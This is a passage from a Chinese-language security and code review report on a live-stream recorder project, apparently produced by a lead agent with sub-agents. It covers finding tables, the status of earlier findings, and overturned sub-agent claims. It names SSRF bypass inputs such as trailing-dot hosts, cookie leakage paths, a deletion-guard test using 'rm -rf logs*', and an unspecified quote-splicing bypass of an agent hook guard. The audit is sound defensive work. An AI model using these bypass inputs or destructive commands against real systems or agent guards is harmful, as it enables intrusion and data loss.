| `src/proto/douyin.proto`（已覆盖 580 行） | — | 无发现（字段与 DESCRIPTOR/`.pyi` 同步核对 0 差） |
| `src/proto/douyin_pb2.py`（已覆盖 130 行） | — | protoc 生成物仅核同步性（47 message 字段/字段号 0 差） |
| `src/proto/douyin_pb2.pyi`（已覆盖 33 行） | — | 部分引用存根（白名单 14），字段无拼写/多余差集 |
| `src/proxy.py` | M-15 | 见 §3–§5 对应编号条目 |
| `src/recorder_status.py`（已覆盖 251 行） | — | 无发现（已覆盖 251 行） |
| `src/room.py`（已覆盖 361 行） | — | 无发现（已覆盖 361 行） |
| `src/scheduler.py` | L-03 | 见 §3–§5 对应编号条目 |
| `src/spider.py` | M-02, M-03, M-04, M-06, M-07, M-08, M-33, M-36, M-37, M-38, M-39, L-01, L-03, L-04 | 见 §3–§5 对应编号条目 |
| `src/srt_writer.py` | L-04 | 见 §3–§5 对应编号条目 |
| `src/startup_cleanup.py` | L-06 | 见 §3–§5 对应编号条目 |
| `src/stream.py` | M-08, M-36, M-38, L-01, L-04 | 见 §3–§5 对应编号条目 |
| `src/stream_select.py` | M-34, M-35, M-37, M-41, L-01, L-04 | 见 §3–§5 对应编号条目 |
| `src/sync_http.py` | M-14, L-01 | 见 §3–§5 对应编号条目 |
| `src/ttwid.py` | L-02 | 见 §3–§5 对应编号条目 |
| `src/ui_fonts.py` | L-09 | 见 §3–§5 对应编号条目 |
| `src/ui_i18n.py`（已覆盖 100 行） | — | 无发现（已覆盖 100 行） |
| `src/ui_icons.py` | L-09 | 见 §3–§5 对应编号条目 |
| `src/ui_scale.py` | M-48 | 见 §3–§5 对应编号条目 |
| `src/ui_theme.py` | M-48 | 见 §3–§5 对应编号条目 |
| `src/utils.py` | M-01, M-33, L-03, L-05 | 见 §3–§5 对应编号条目 |
| `src/video_postprocess.py` | L-03, L-05 | 见 §3–§5 对应编号条目 |
| `src/web_api.py` | M-02, M-05, M-09, M-10, M-12, L-01, L-07 | 见 §3–§5 对应编号条目 |
| `src/web_config.py` | M-05, M-09, M-11, M-12, M-13, L-07 | 见 §3–§5 对应编号条目 |
| `src/web_models.py`（已覆盖 211 行） | — | 无发现（已覆盖 211 行） |
| `src/web_tray.py`（已覆盖 545 行） | — | 无发现（已覆盖 545 行） |
| `src/ws_client.py` | L-02 | 见 §3–§5 对应编号条目 |
| `web.py`（已覆盖 459 行） | — | 无发现（已覆盖 459 行） |
| `web/app.js` | L-08 | 见 §3–§5 对应编号条目 |
| `web/index.html` | L-08 | 见 §3–§5 对应编号条目 |
| `web/motion.js`（已覆盖 246 行） | — | 无发现（已覆盖 246 行） |
| `web/style.css`（已覆盖 596 行） | — | 无发现（已覆盖 596 行） |

主表统计：132 个文件中 **67 个文件**映射到至少一个 S/M/L 条目，**65 个文件**无发现（含仅做哈希/同步性对账项）。横向结构度量族 L-01 还覆盖其他超长函数/深嵌套所在文件（见 L-01 表格，不逐文件重复标记）。

### 6.2 测试、门禁相关测试文件与其它有发现文件索引（主精读范围外但正文已给精确行号）

| 文件 | 涉及问题编号 | 一句话结论（精确行号见对应条目） |
| --- | --- | --- |
| `tests/test_pyright_config_parity.py` | M-16 | 只锁特定键一致、不拒非法顶层键，放过 `pyrightconfig.json` 的 `license` 键（L18-25, L48-100） |
| `tests/test_review_20261226_regressions.py` | M-45 | 新增回归锁 4 处断言可假绿（L74-79, L110-113, L198-211） |
| `tests/test_test_hygiene.py` | L-12 | R1 漏 Name/深路径 stdlib patch，R10 只数 `is_alive` 且自检函数分叉（L176-187, L1484-1500, L1544-1565） |
| `tests/test_spider.py` | L-12 | L366 自比较恒真断言；另 L650-667 测试命名承诺回退但只断言 `is None`（该测试语义修正见 §7.2，不单列 M） |
| `tests/test_xhs_live_links.py` | L-12 | L322 幂等测试只做两次调用自比较，未钉固定期望 dict |
| `tests/test_gui_qt_window.py` | L-12 | L171-173 内置语言缺失时用 `pytest.skip` 掩藏退化 |
| `tests/test_agent_hook_guard.py` | L-12 | L337、L447、L463 共 3 处 `subprocess.run` 未传 `timeout=` |
| `tests/test_build_exe.py` | L-12 | L1400 `subprocess.run` 未传 `timeout=` |
| `tests/test_check_coverage.py` | L-12 | L480 `subprocess.run` 未传 `timeout=` |
| `tests/test_ci_retry_action.py` | L-12 | L345 `subprocess.run` 未传 `timeout=` |
| `tests/test_regression_gates.py` | L-12 | L401 `subprocess.run` 未传 `timeout=` |
| `tests/test_run_gates.py` | L-12 | L100 `subprocess.run` 未传 `timeout=` |
| `tests/test_scripts_error_paths.py` | L-12 | L431 `subprocess.run` 未传 `timeout=` |
| `tests/test_main_fixes.py / tests/test_stream_select.py` | L-12 | 11 处深路径 `patch('src...time.sleep')`（`test_main_fixes.py:369,412,420,431,446`；`test_stream_select.py:871,937,1274,1286,1299,1509`） |


---

## 7. 结论性核对

### 7.1 上一轮遗留项核对（逐项对照基准报告 `docs/worklog/CODE_REVIEW_2026-12-26.md` 的 3S / 23M / 6L 共 32 项）

上轮报告基准为 `faad46f`（2026-12-26），其后只有 `534c951` 一次整改提交。下表逐项给出本轮在 HEAD `534c951` 上的真实状态与去向。

| 上轮编号与问题 | 当前真实状态 | 依据（现行行号/实测）与本轮去向 |
| --- | --- | --- |
| S-01 首请求 Cookie 外带（5 平台 + `async_req` 入口） | **已修**（主线；但独立副本未回灌、新增锁有假绿） | 主线 5 平台 host 白名单与 `async_req` 入口前置内网拒绝已生效（主控实跑回归锁 100 用例通过；主控摘除入口判据后请求才走到 `_acquire_client`，证明入口防线代码确实存在且默认生效）。独立副本同类问题新列 **S-02**；回归锁假绿新列 **M-45**。 |
| S-02 独立副本 SSRF 尾点绕过 | **部分修复** | `standalone:496` 已加 `rstrip(".")`，主控实测 `127.0.0.1.`、`localhost.`、`metadata.google.internal.` 尾点 3 个全部返回拒绝原因（旧尾点形态已修）。但独立副本平台解析首请求仍带 Cookie 触达内网/外域（新 **S-02**），入口内网闸仍缺失。 |
| S-03 删除守卫 `logs*` 通配绕过 | **已修**（另有新绕过面） | 主控实测 `rm -rf logs*`、`LOGS`、`logs/*` 均返回 `R-CLEAN-SCOPE`；`test_agent_hook_guard.py` 全绿。新发现的引号拼接绕过见 **M-42**。 |
| M-01 异常文本未脱敏落日志（60+ 处） | **部分修复** | `src/logger.py:112-125` 新增 `_room_patcher` 已对 `record["message"]` 统一脱敏（主控实测 message 中 `token=` 已掩成 `***`）；但 traceback 异常文本仍明文（本轮 **M-02**），`mask_credentials` 自身有 4 类绕过（本轮 **M-01**）。 |
| M-02 `is_credential_key` 漏 `X-Api-Key` | **已修** | `src/utils.py:1216` 已加 `.replace("-", "").replace("_", "")` 归一，实测 `X-Api-Key=True`、`X-Api-Version=False`。`credential` 词形漏剥属新轻微项（**L-05**）。 |
| M-03 `sync_http` 跨源重定向未剥头 | **部分修复** | urllib 直连分支已加 `src/sync_http.py:88-96` 跨源剥头并通过回归锁；代理 `requests` 分支仍走默认自动跳转无逐跳内网守卫，且两侧剥头判据差 `xy-common-params`（本轮 **M-14**，潜伏）。 |
| M-04 SMTP STARTTLS 失败仍明文 `login()` | **已修** | `msg_push.py:362-370` `starttls` 失败仅告警后 `return {"success": [], "error": receivers}` 中止发送，不再继续 `login()`（主控 Read 确认）。 |
| M-05 Web 掩码写侧 `strict=True` 遇重复键失效 | **已修** | `src/web_api.py:1258` 已改为 `ConfigParser(interpolation=None, strict=False)` 且读失败 fail-closed（P05 实读 L1258-1269，主控 Grep 核实 `strict=False`）。 |
| M-06 构建签名档 `sig_url` 绕过在线主机白名单 | **已修** | `build_exe.py:1129` 已对 `sig_url` 跑 `_pin_source_url_allowed` 再进 `:1131` `urlopen`；默认跟随重定向目标未复检属新增轻微项（**L-06**）。 |
| M-07 Node TOFU TOCTOU 与 zip 非独占无锁 | **大部已修** | 单次 `has_baseline` 判定（`node_install.py:202`）、目录锁装饰器与 `open_exclusive`（`:362`）已接入；残留 `FileExistsError` 回退非独占 `open("wb")` 见 **L-06**。 |
| M-08 启动清理 `__pycache__` 未拒符号链接/联结点 | **大部已修** | `startup_cleanup.py:200` 已拒 `is_symlink() or is_junction()`，内部 entry `:139` 亦拒链接（主体已闭环）；顶层 `src` 目录自身链接的边角见 **L-06**。 |
| M-09 在线响应与 tar.xz 解压无上限 | **部分修复** | 清单/签名响应已有 `_PIN_RESPONSE_MAX_BYTES`、zip 链已有 `_NODE_ZIP_*` 与 `unzip_file` 上限、运行期三链下载有字节上限、Linux tar 有字节与压缩比限制（`ffmpeg_linux_download.py:680-694`）；但构建侧 `_download_file` 与两处 tar 解压仍无上限（本轮 **M-21**），Linux tar 无成员数上限（**L-06**）。 |
| M-10 Web 端点资源与输入边界（DNS/SSE/`web_port`/NUL） | **部分修复** | `web_port` 1..65535 已拒（回归锁通过）、NUL/控制字符 400 已修（P05 TestClient 实证）、SSE 已加全局上限 8 返 429、DNS 已加 5s 超时 join（`web_config.py:462-483`）；但新修法残留 SSE 启动前计数泄漏与 DNS 超时线程无上限累积（本轮 **M-12**）。 |
| M-11 `config.ini` 两把独立写锁不互斥 | **部分修复** | `main.file_update_lock` 已统一为 `web_config._config_write_lock` 别名（P05/P10 核实无第三把写锁，原「两锁不互斥」已消除）；但 `read_config_value` 在锁外拿旧内存快照整份写回仍丢并发更新（本轮 **M-27**）。 |
| M-12 生命周期标志无锁竞态与 `connect()` 吞 `CancelledError` | **已修** | `collector.py` 四处 `room_closed` 均经 `_closed_report_lock` + `_mark_room_closed_reported()` 原子去重、`_rollback_start` 已复位 `_stop_called`；`ws_client.py` `CancelledError` 清理后正确 `raise`（P10/P08 实读核证）。 |
| M-13 平台流地址空值/类型与 `record_url` 兜底族 | **部分修复** | 已修：映客/浪Live/京东 `m3u8_url or flv_url`、ShowRoom 空响应收回 `is_live=False`、Flextv 原 `cast(str)` 处、淘宝 `sorted(None)`、PopkonTV `statusCd` 复查、`ui_scale.py` `OverflowError` 捕获、`recorder_status.py` 宽异常兜底、`bilibili` `user_info` 判 dict、`main.py:2614` 补 `json_data and` None 短路（多处经主控 Grep/Read 核实）。仍存/新见 5 平台零流地址假开播（**M-37**）、`stream.py` 类型边界（**M-38**）、微博契约冲突（**M-36**）。 |
| M-14 JSON/URL/脚本参数手工拼接走私族 | **部分修复** | 已修：`url.split("room_id=")` 全文件 Grep 0 命中、SOOP `bj_id` `quote`、TikTok `codec=` 分隔与编码（`stream.py:608-609`）、录后脚本首 token 判 Python + `shlex.join`（`main.py:1529-1557`）。残余 `&codec=` 未对齐（**M-08**）、子串路由（**M-06**）、ID 提取与未 `quote`（**M-07**）。 |
| M-15 Tars 协议边界与 Rust `trim()` 差分 | **部分修复** | Python `_tars.py` 边界 `_need` 与负长度拒绝已修（主控实测负长度抛 `ValueError`）；Rust `clean_name` 已改 `trim_matches(py_isspace)`。但 Rust `skip_inner` 未同步负长度修复（**M-40**），`host_in_platform_list` 仍 `.trim()` 与深度无上限（**L-10**）。 |
| M-16 GUI 配置覆盖、启动健壮性与 ICO 校验族 | **部分修复** | 主窗口四子项与 ICO 读侧上限及三子句校验均已修（P11 实读核实）；但高级设置弹窗漏同步 `"reload"`（本轮 **M-47**），ICO 回归锁只测 1/3 子句（本轮 **M-45**）。 |
| M-17 前端/后端状态一致性与配置生效族 | **大部已修** | 已修：`api()` 超时覆盖 `resp.text`、认证横幅撤销、托盘 `stop_when=None` 不起表且更正注释、坏图标 `isNull` 回落、`_web_url` `0.0.0.0` 转回环与 IPv6 方括号、GUI 状态缓存并入语言码、`i18n.set_language` 原子替换（P06/P10 实读核实）。残余小项：`_probe_seq`（L-03）、图标绝对路径回显（L-07）、字体启动未应用（M-51）。 |
| M-18 凭据/上传目录排除为黑名单 | **已修**（另有已跟踪文件问题） | `.gitignore`/`.dockerignore` 已含 `config/*.ini`、`config/icons/`、`config/fonts/`（回归锁通过），`Dockerfile:178` 注释与 `.dockerignore` 一致。但已跟踪的 `config/URL_config.ini` 不受 ignore 约束的问题另列本轮 **M-46**。 |
| M-19 mypy 门禁转红（`no-any-return`） | **已修** | 主控实跑 mypy 本机 / `--platform linux` / `--platform win32` / `--python-version 3.15` 四趟全部 **rc=0**（缓存定向 `%TEMP%`）。 |
| M-20 弹幕退避期无字节上限与 Twitch `_line_buf` 无上限 | **大部已修** | 弹幕退避期已加 `2x` 硬顶且到期自愈回收（主控实跑回归锁通过）；Twitch 已加 64KB 缓冲上限与 `start()` 清零。残留 `_on_ws_ready` 内部重连不清缓冲（**L-10**）。 |
| M-21 发布/运维脚本与配置写回死路径族 | **部分修复** | 已修：VBS `expectedName` 改实际进程名、`Dictionary.Exists` 与 taskkill rc 检查、`http_config` SSL 联动解耦、`build_exe.py:1560` `assets` 非 list 判型回退（主控 Read 核实）、`web.py` 线程启动移入 try、`agent_hook_guard` `git checkout -- 具体文件` 注释与实现一致、standalone 写 `q` 守护线程。仍存：`config_io` 写回快照覆写（**M-27**）；VBS `failedCount` 回归锁断言弱（**M-45**）。 |
| M-22 JS/CSS 注释剥离不识别字面量假绿 | **部分修复** | `strip_js_comments` 已正确保留含 `//` 的字符串字面量与模板字符串（主控探针确认二者不等签名）；但 JS 正则字面量（`return /[//]/`）与 HTML 字符串内 `<!--` 仍被误剥致等价 `rc=0`（本轮 **M-24**）。 |
| M-23 `smoke_test.py` 配置畸形校验漏 `url/path/method` | **大部已修** | `url`/`path`/`method`/`expected_status`（拒 bool）/`expect_contains` 元素类型均已前置校验退 rc=2（主控 Read `:118-167` 及 P14 畸形子进程测试确认）；残余 `expect_json` 非 dict 响应假绿（**M-25**）与无 `base_url` 非 URL 字符串退 rc=1（**L-05**）。 |
| L-01 结构度量族 | **仍存在** | `ast_probe.py` 源码口径仍测得长函数 12、多形参 9 等（详见本轮 L-01 阈值与计数表），属随功能演进渐进重构的备案项。 |
| L-02 无界缓存、共享引用与锁细节 | **部分修复** | `RSTR_RE_CACHE` 已改上限 16 + `Arc`（`lib.rs` 源码已改，本地 `.pyd` 重编提醒见 §2.4）、`scheduler._recording_limit`/`dynamic_mode` 读写已加锁（P10 核实）；`fetch_cookies` 三处仍共享 dict（本轮 **L-02**）。 |
| L-03 重复实现、死代码与注释失实族 | **部分修复** | 带宽排序与 `get_live_domain` 已收编单 helper、`dashboard.INFO_KEYS`、`settings_dialog` 死 import、JS 隐式全局、`check_skill` 死 `warnings` 均已清；残余 `get_huajiao_sn`、`_probe_seq`、恒真 if 与 patcher 过时注释（本轮 **L-03**）。 |
| L-04 正则/解析/边界细节族 | **部分修复** | 已修：正则 lookahead 漏 `#`、PopkonTV `statusCd`、连接 `replace` 计数、proxy IPv6 校验、`logger.__all__`、`src/__init__.py` `parse_config_bool`、`check_coverage` 非 dict 退 2、配置 URL 反斜杠混淆拒绝、Authorization 逗号截断；剩余解析小边界归入本轮 L-04/L-05/L-06。 |
| L-05 CLI/入口与前端小缺陷族 | **大部已修** | 信号注册移入函数、`index.html` `httpToHttps` 只改前缀、VBS `Exists`/rc、`build_exe` node zip 成员白名单、前端 `data-masked` 掩码、各列表代次判据、动态文案语言刷新与 `configSaving` 重入闸均已修（P06 核实）；少量前端下拉/属性小残留见 **L-08**。 |
| L-06 CI/部署与供应链备案族 | **部分修复** | pre-commit 已排除 `src/javascript/`、`retry` 末次不再 sleep、`issue-translator.yml:34` 已补 `timeout-minutes: 10`、`motion.js` 回退已改 16ms 可取消；但 pre-commit/retry 锁断言弱（**M-45**）、CI 复用输出丢 stderr（**M-23**）与 ignore/ruff 同步锁小项（**L-11**）。 |

**上轮 32 项状态统计**：完全**已修** 9 项、**大部已修** 6 项（仅剩轻微子项）、**部分修复** 16 项（主路径或部分子项已修，旁路/残余面未闭环，已逐项指向本轮对应编号）、**仍存在** 1 项（L-01 结构度量备案）。这说明上轮整改确实有实质进展，但「修了主干、漏了孪生/边界」与「锁断言本身不严」是本轮遗留问题高发的主要原因。

### 7.2 子代理断言被主控推翻、降级或修正（方法学透明，不静默删除）

| 子代理断言 | 主控复核实测（含命令/代码依据） | 处理与去向 |
| --- | --- | --- |
| **P08-01**：`async_http.py` `_build_hop_guard` 挂在 `response` 事件钩子而非 `request` 钩子，302 跳内网时已向内网发出请求才拦（报 **M**） | 主控实读 `src/async_http.py:673-676` 原文：「残余风险（登记，不假装已闭合）：response 钩子在该跳响应头已收到之后触发，跳转那一跳的出站连接已经发生；本层保证的是结论/日志/响应体不外流且不再继续跟随。要在建连前拦断只能改用 request 钩子，代价是每跳两次判定（含两次 getaddrinfo），未取。」独立副本 `standalone:212-214` 注释亦显式互点名并复制同一取舍 | **不列本轮新 M（按仓内明确登记的刻意残余风险豁免，白名单规则 4）**。改 `request` 钩子消除预连接出站属于架构权衡变更，作为建议留在 §7.4 SSRF 残余面说明，不冒充「新发现的未登记缺陷」。 |
| **P07-03**：m3u8 派生跳 `_is_derived_hop_allowed` 只查字面量 IP 不查域名/DNS，内网域名在响应钩子前已发 GET（报 **M**） | 主控实读 `src/async_http.py:681-682`（已登记残余风险清单里**直接点名** `_is_derived_hop_allowed` 那份只认字面量的派生地址闸门）及 `src/stream_select.py:524-525`（「**未经结构化的主机名一律放行**：本层只做「离线即可定罪」的字面量判定（承上方「不做 DNS 解析」的既有取舍），泛域名由逐跳复检钩子兜」） | **不列本轮新 M（出处明确登记，降为观察说明）**。已记入 §7.4 残余风险面供后续架构评估参考。 |
| **P07-05**：非 m3u8 FLV 源 HEAD 非 2xx/`text/html` 非末位候选不做 Range GET 回落即判 False，违反「HEAD 非 2xx 一律回落」硬约束（报 **M**） | 主控 MockTransport 实测确认非末位 FLV HEAD 405+`text/html` 确实只发 1 次 HEAD 返回 False；但核查出处 `.agents/skills/dlr-domain-constraints/references/source-probe-reachability.md:21-24`：该文档把「斗鱼 hw CDN HEAD 回 405+text/html，ffmpeg 实际 GET 正常」明确放在 **`## 末位候选放行`** 小节下，且规定 `last_resort=True` 必须放行，非末位走 content-type 启发式正是该文档规定流程 | **不采纳为新 M（推翻「违反硬约束」定性）**。真正让本应拿 `last_resort=True` 的候选拿不到保护的是顺序 bug，已单列为 **M-34**。 |
| **P03-M3 子项①**：B站 `durl: []` 时 `return None` 跳过 v2 `getRoomPlayInfo` 主回退属生产 **M** | 主控实读 `tests/test_spider.py:683-684` 注释：「首响应给非 0 code：getRoomPlayInfo 回退只在 playUrl code!=0 时触发（**code==0 且 durl 空是「无可用清晰度」直返 None 的既有语义**）」；且 `test_empty_durl_list_returns_none`（`:670-676`）专门断言空 durl 返回 None | **推翻该子项（刻意语义，不报缺陷）**。`durl=[{"url": None}]` 元素未判空的边界下游 `select_source_url` 有空地址保护（不会把坏地址送 ffmpeg），作为轻微信念观察，不另列 M。 |
| **P03-M3 子项②**：`tests/test_spider.py:650-667` `test_play_url_empty_durl_fallback` 测试假绿报 **M** | 主控 Read 该测试：`room_info_resp` 里写的是 `live_status: 0`（未开播，即便调了 v2 按定义也返 None），断言只有 `result is None`，测不出「v2 是否被调用」；但下一用例 `:670` 明确锁的就是空 durl 返 None | **降级为测试命名/注释误导观察（不列 M）**，记入 §6.2 `test_spider.py` 行备注，建议改测试名或补调用次数断言以免与 `:670` 用例语义重复误导读者。 |
| **P10 [2]**：`_redact_ini_secrets` 把缩进敏感键一律当续行漏抹（子代理断言紧随他键的缩进敏感行也会明文进备份） | 主控做两组对照探针：紧随他键的 `  sessionid=...` 在 `configparser` 中确为续行且被 `_looks_like_secret_value` 值型脱敏二次兜住（输出 `douyin = ***` + `  ***`，**不泄漏**）；而**节首缩进键**（`[Cookie]\n  sessionid=...`）在 `configparser` 中是独立键，脱敏输出原样明文（**泄漏，True**） | **部分修正证据与触发边界后采纳为中等 M-28**。正文只保留经实证成立的「节首缩进键/无上一条可续键时」泄漏场景，避免夸大误报面。 |
| **P08-02**：`cookie_cache.fetch_cookies` 三条返回路径返回共享 dict 引用（报 **M**） | 主控内存探针确认返回同一引用属实（改返回值后下次缓存命中读到被改值）；但抽查生产消费点 `spider.py:2404`、`ttwid.py:146` 等均只 `.get()` 只读，无当前 mutating 调用方 | **降级为轻微，并入 L-02**。 |
| **P05-01**：`toggle_room` 启用预置注释内网 `.flv` 可让内网地址进 ffmpeg `-i` 造成内网请求（报 **M**） | 主控 `TestClient` 实测 `POST /api/rooms/toggle` 返回 200 取消注释属实，`main.py:5679` 也按 `.flv` 后缀准入；但实读下游 `select_source_url` 候选循环前内网闸与选中落地前 `internal_stream_target_reason`（`src/stream_select.py` 注释「早于 `_probe_in_backoff`……命中即一个字节都不发」）确认内网目标到不了 ffmpeg | **降级为轻微 L-07（写入口校验一致性缺口）**，从 SSRF 维度移除其「已可触达内网请求」结论。 |
| **P05-08**：`set_language` 锁外改全局内存语言态（报 **M**） | 分区受控双线程探针属实，但需管理员两个 `PUT /api/language` 在毫秒级交错（或单次写盘失败与另一次请求交错），后果仅限界面语言与文件暂时不一致且可重新切换恢复 | **降级为轻微，并入 L-07**。 |
| **P11-6**：弹幕页 `time.localtime` 漏捕 `OSError`（报 **M**） | 主控实测 `time.localtime(1e18)` 在 Windows 抛 `OSError` errno 22 属实，代码 `:282` 仅捕 `ValueError, OverflowError`；但 `ts` 正常由本地 `danmaku_monitor` 写当前 Unix 时间戳产生，需本地 JSONL 文件被外部损坏才出现 1e18 | **降级为轻微，并入 L-09**（保留 `except` 补 `OSError` 建议）。 |
| **P01-04**：`_resolve_platform_stream` 把 handler 异常吞成 `unrecognized` 返回 None 不计 `record_error`（报 **M**） | 实读 `main.py:3471-3480` 注释明确写「内部 cookie/token 回写会走 utils.update_config（未包异常）……回写只是缓存优化，失败只告警」「本轮按未识别处理」——吞异常不报熔断属刻意设计；仅捕获范围（包住整个 `handler(ctx)`）比注释所称「回写」更宽，顺带吞了 handler 内其它网络异常 | **不按 M 报（刻意设计）**；把「捕获范围宽于注释」的轻微观察并入 **L-05**（正文已收录，位置 `main.py:3474-3493`）。 |
| **P03-M1 等的三处夸张或归属偏差**（①「`is_live=True` 会提前 `record_success` 撤销退避」；②把快手 `representation=None` 与虎牙纯 HLS `record_url=None` 同主问题并列；③把 `src/spider.py:3772` 标为 YouTube） | ① 主控 Read `main.py:4073-4076` 注释明确「解析成功即上报成功样本：half-open 探针依赖本轮结果闭环」属刻意设计；② 快手 `:1342-1343` 注释明确写旧 list 分支「上游已不再下发（实测取不到流），代码保留未删」；虎牙 `record_url=None` 时 `m3u8_url` 非空可由 `select_source_url` 选出；③ 主控 AST 区间核对确认 `:3772` 属于 `get_winktv_stream_data`（WinkTV），YouTube 清单调用在 `:6608` | ① 从 M-37 影响中剔除 `record_success` 指控，只保留 `main.py:4167-4182` 假开播推送与选源空转；② 快手旧分支降为轻微信念附注（M-37 末尾/L-03），虎牙只作附带说明；③ **修正平台归属与调用行清单后采纳为 M-03**（核心跨域 Cookie 外带已经主控独立复跑确认）。 |
| **P02-08**：`check_version.py` 在 `zh_CN.po` 被删时报 `[OK]` 退 0（报 **L**，违背 `:12` 退出码字面） | 实读 `check_version.py:151-154` 注释明确说明：「文件缺席也返回 None，但**不**是「查不到就算通过」：同一条缺失会被门禁块里的 `scripts/compile_po.py` 以 rc=2 拦下（它找不到 PO_PATH），不必在这里重复报一份」；主控核对 AGENTS 门禁块顺序 `compile_po.py --check` 在 `check_version.py` **之前**（151 行 vs 152 行） | **推翻不列为缺陷（有明确注释出处且全链路门禁顺序 fail-closed）**。单独直调 `check_version.py` 返回 `None` 是该分工的有意实现。 |
| **P08-07**：`run_node_script_async` 内外层同值 `timeout` 导致外层先超时（报 L，作为设计不当） | 实读 `src/utils.py:357-366` 注释明确写「**外层预算刻意与内层同值**：调用方拿到的最坏等待就是 timeout」 | **尊重「同值」刻意设计不按设计缺陷报**；仅把实际后果差异（调用方拿到 `asyncio.TimeoutError` 而非注释暗示的原样 `subprocess.TimeoutExpired`、回收发生在后台线程）作为轻微备注写进 **L-05** 供调用方异常处理对齐参考。 |
| **供应链浮动的既定备案项**（第三方 action 大部分用浮动 tag；`issue-translator.yml` 浮动动作 + `issues: write`；`build-release.yml` 仅构建路径授 `contents: write`；`trivy` `exit-code` 未设非零） | 主控与 P14 核实：`issue-translator.yml` 本轮已在 `:34` 补 `timeout-minutes: 10`，且全仓 5 个 workflow **均无 `pull_request`/`pull_request_target`**（均手动触发或固定分支）并有 MIN-17 隔离头注释；`build-release.yml:262-265` 有明文认领注释；`docker-publish.yml:17-25` 与 `trivy.yml:7-22` 均有 MIN-17/advisory 备案出处 | **按白名单规则 4（有出处的刻意备案）不列 S/M 新缺陷**，在 §7.4 与 L-11 口径说明中保留现状陈述。 |
| **历史高风险模式排查后核实为 0 违规的项**（`importorskip` 未传 `exc_type=ImportError`；`patch.dict(os.environ)` 污染；源码注释悬空 `test_*.py` 锁引用） | P15 全量扫描 + 主控抽核：`importorskip` 共 6 处全部传了 `exc_type=ImportError` 且探测子模块；`patch.dict(os.environ)` 实际调用 0 处；源码注释中具名 `test_*.py::test_*` 悬空引用 **0** 处 | **0 违规，不写入问题清单**（判据与读数写入 §7.4/L-12 证明已覆盖排查且当前干净）。 |
| **主控复核过程对「未走到目标行探针」的排除声明**（方法学自证） | 主控首轮复跑代理报告的平台边界断言时，曾因子代理输入桩未匹配精确 HTML 正则/JSONP 包裹/`props.pageProps.channel` 结构，得到 Flextv/淘宝/网易CC 返回 `is_live=False`（实际没走到被指控行，属「假阴性探针」）。主控逐一 Read 源码正则（如网易CC `:3448-3450` 要求 ` crossorigin="anonymous">` 且紧跟 `</script></body>`、淘宝 `jsonp_to_json` 需包裹函数调用）修正桩输入后，**5 处全部复现 `is_live=True` 零流地址**；另 `_check_egg_info` 首轮因写盘换行翻译差异返回 False，改 `newline=""` 干净写入后复测返回 True | **所有写入 M-19/M-37/M-38 的结论均以「修正桩后确实走到目标行并产出预测输出」的复跑为准**；任何未走到目标代码路径或仅由注释猜测的候选均未凭代理一句话采纳。 |

### 7.3 审查期内被并发工作包修复的项

**无。** 审查起点（10:46:52）与中途复核（11:01:49）、全部代理结束复核（11:27:46）期间 `git status --porcelain` 均为 0，跟踪文件 sha256 基线 `changed=0 added=0 removed=0`，无并发包改盘，故不存在「期内被并发工作包修复」的条目。定稿 verify 结果见附录 A.3。

### 7.4 全仓健康度横向结论（按防线面给实测读数与判据，不写空泛「整体良好」）

| 面 | 实测读数与判据 | 结论 |
| --- | --- | --- |
| 命令/代码注入与反序列化 | 全仓生产代码 AST `shell=True` 0 处（`run_gates.py` 仅对含 shell 结构符的门禁命令自管 `shell=True`）；`eval`/`exec` AST 扫描全仓 3 处全在 `tests/` 受控 `exec` 探针（生产 0，JS `x-bogus.js` 固定字面量 `eval("require('crypto')")` 属白名单 7）；`pickle`/`marshal`/`yaml.load` 生产 0（仅 `yaml.safe_load`）；`.github/**` 中 `${{ github.event/inputs }}` 直接嵌入 `run:` bash 命令体 **0 处**（`retry/action.yml` 全走 `env:` 中转），5 个 workflow 均无 `pull_request_target` | **健康**。参数未 `quote` 拼接（M-07/M-08）主要影响 API 参数走私与 URL 形态，未发现命令注入。 |
| XSS / CSRF / Web 公开面 | `web/app.js` 全文 23 行 `innerHTML`（注释 8 + 赋值 15），15 处赋值插值**逐处核证漏转义 0**（`esc()` 实测转义 `& < > " '` 5 字符）；`outerHTML`/`insertAdjacentHTML` 0；同源本地静态资源无 CDN SRI 面；非幂等请求有 Origin/`Sec-Fetch-Site` 防线（主控错误 Origin 的 POST 实测 403 拒绝）；公开白名单无写接口；`config.ini` 基线敏感键全空 | **XSS/CSRF 健康**；会话生命周期与敏感配置回显自定义键有缺口（**M-10、M-11**），Web 写侧行拼接可污染已校验值（**M-05**）。 |
| 凭据脱敏与外带 | 基线 `config.ini` Cookie/密码/token 全空；`mask_credentials` 对常规 query/header/INI 生效，但代理含多 `@` 口令尾段、JSON 转义 `\"`/`\u` 键、Cookie 分号后续段可逃逸（**M-01**），loguru traceback 异常末行绕过 patcher（**M-02**）；跨域 m3u8 与抖音 HTML 兜底首请求携带 Cookie（**M-03**）、SOOP 明文 HTTP 带 Cookie（**M-04**）；独立副本首请求路由外带（**S-02**）及跨源剥头/域判/userinfo 差分（**M-52～M-54**） | **不健康（本轮风险最集中的面之一）**。防线已有地基（patcher 已存在、主线 S-01 已修），需优先补 traceback 过码与副本/首跳 host 白名单收口。 |
| SSRF 与内网隔离 | `async_req` 入口与 `stream_select` 候选/落地前均已调用内网判定（S-01 主线已修，IP 字面量含十进制/十六进制/八进制/尾点/IPv4-mapped 均拦截）；**已登记残余风险（源码明确出处，未列本轮新 M）**：response 钩子在建连后判拒（`async_http.py:673-676`）与派生地址闸只查字面量不查 DNS（`async_http.py:681-682`、`stream_select.py:524-525`），DNS 重绑定窗口未闭合 | **主线主体健康、残余窗口有登记**；独立副本入口未接内网闸（**S-02**）、Web 行拼接改 host（**M-05**）与 Rust 非法 IPv6 差分（**M-41**）为确定性缺口。 |
| 运行时二进制与发布完整性 | JS 5 文件 SHA256 与 `_JS_SHA256_EXPECTED` **5/5 一致**；运行期 Node/ffmpeg 下载有目录锁、`open_exclusive` 与字节上限（已修大部）；但发布 CI 的 `DLR_RUNTIME_SHA256` 全表注入让 `--pin-source adopt` 完全失效并制造 URL/哈希错配（**S-01**），发布 zip 缺 `StopRecording.vbs`（M-20），构建下载/tar 解压无上限（M-21），`release-guard` 可误删正式 Release（M-26） | **发布链高风险（S-01 必须 P0 处理）**。本地静态门禁测不出跨 workflow + CLI 参数组合的 adopt 中和。 |
